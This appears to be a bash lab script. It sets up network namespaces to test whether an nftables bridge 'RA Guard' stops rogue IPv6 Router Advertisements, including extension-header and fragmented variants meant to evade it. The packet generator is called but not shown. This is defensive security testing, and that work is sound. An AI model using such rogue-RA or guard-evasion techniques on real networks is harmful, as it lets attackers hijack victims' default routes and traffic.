#!/usr/bin/env bash
# PILOT v2 (go/no-go): rogue IPv6 RA vs an nftables bridge "RA Guard".
# Shows (1) the attack lands, (2) a guard blocks the plain variant,
# (3) whether extension-header / fragmented variants evade the guard.
# Isolated lab only (network namespaces on a throwaway host). Idempotent.
set -u
BR=brlab; VNS=victim; ANS=attacker
VV=v-vic; VA=v-att; PV=p-vic; PA=p-att
RLL="fe80::babe"; RPFX="fd00:dead:beef"
SR=/root/send_ra.py

cleanup(){ ip netns del $VNS 2>/dev/null; ip netns del $ANS 2>/dev/null
           nft delete table bridge raguard 2>/dev/null; ip link del $BR 2>/dev/null; }
trap cleanup EXIT; cleanup

setup(){
  ip link add $BR type bridge; ip link set $BR up
  ip netns add $VNS; ip netns add $ANS
  ip link add $VV type veth peer name $PV; ip link add $VA type veth peer name $PA
  ip link set $PV netns $VNS; ip link set $PA netns $ANS
  ip link set $VV master $BR up; ip link set $VA master $BR up
  ip netns exec $VNS ip link set lo up; ip netns exec $VNS ip link set $PV up
  ip netns exec $ANS ip link set lo up; ip netns exec $ANS ip link set $PA up
  ip netns exec $VNS sysctl -qw net.ipv6.conf.all.disable_ipv6=0
  ip netns exec $VNS sysctl -qw net.ipv6.conf.all.forwarding=0
  ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.disable_ipv6=0"
  ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.accept_ra=2"
  ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.accept_ra_defrtr=1"
  ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.autoconf=1"
  sleep 2
}
reset_victim(){ ip netns exec $VNS ip -6 addr flush dev $PV scope global 2>/dev/null
                ip netns exec $VNS ip -6 route flush proto ra 2>/dev/null
                ip netns exec $VNS ip -6 route flush dev $PV 2>/dev/null; sleep 1; }
took(){ ip netns exec $VNS ip -6 route show default 2>/dev/null | grep -q "$RLL" && return 0
        ip netns exec $VNS ip -6 addr show dev $PV 2>/dev/null | grep -q "$RPFX" && return 0
        return 1; }
guard_on(){ nft -f - <<NFT
table bridge raguard {
  chain c { type filter hook forward priority -200; policy accept;
    iifname "$VA" icmpv6 type 134 drop
  }
}
NFT
}
fire(){ ip netns exec $ANS python3 $SR --iface $PA --variant "$1" --count 3 >/dev/null 2>&1; sleep 3; }

setup
echo "== S1 plain, NO guard =="; reset_victim; fire plain
if took; then echo "  SUCCESS"; S1=ok; else echo "  no effect"; S1=no; fi
echo "== S2 plain, guard ON =="; guard_on; reset_victim; fire plain
if took; then echo "  guard FAILED"; S2=fail; else echo "  BLOCKED"; S2=blocked; fi
echo "== S3 extension-header variant, guard ON =="; reset_victim; fire eh
if took; then echo "  EVASION (eh landed)"; S3=evasion; else echo "  eh blocked/not-accepted"; S3=blocked; fi
echo "== S4 fragmented variant, guard ON =="; reset_victim; fire frag
if took; then echo "  EVASION (frag landed)"; S4=evasion; else echo "  frag blocked/not-accepted"; S4=blocked; fi
echo
echo "SUMMARY  S1_plain_noguard=$S1  S2_plain_guard=$S2  S3_eh=$S3  S4_frag=$S4"
echo "GO if S1=ok AND S2=blocked (rig works); evasion shown if S3 or S4 = evasion"
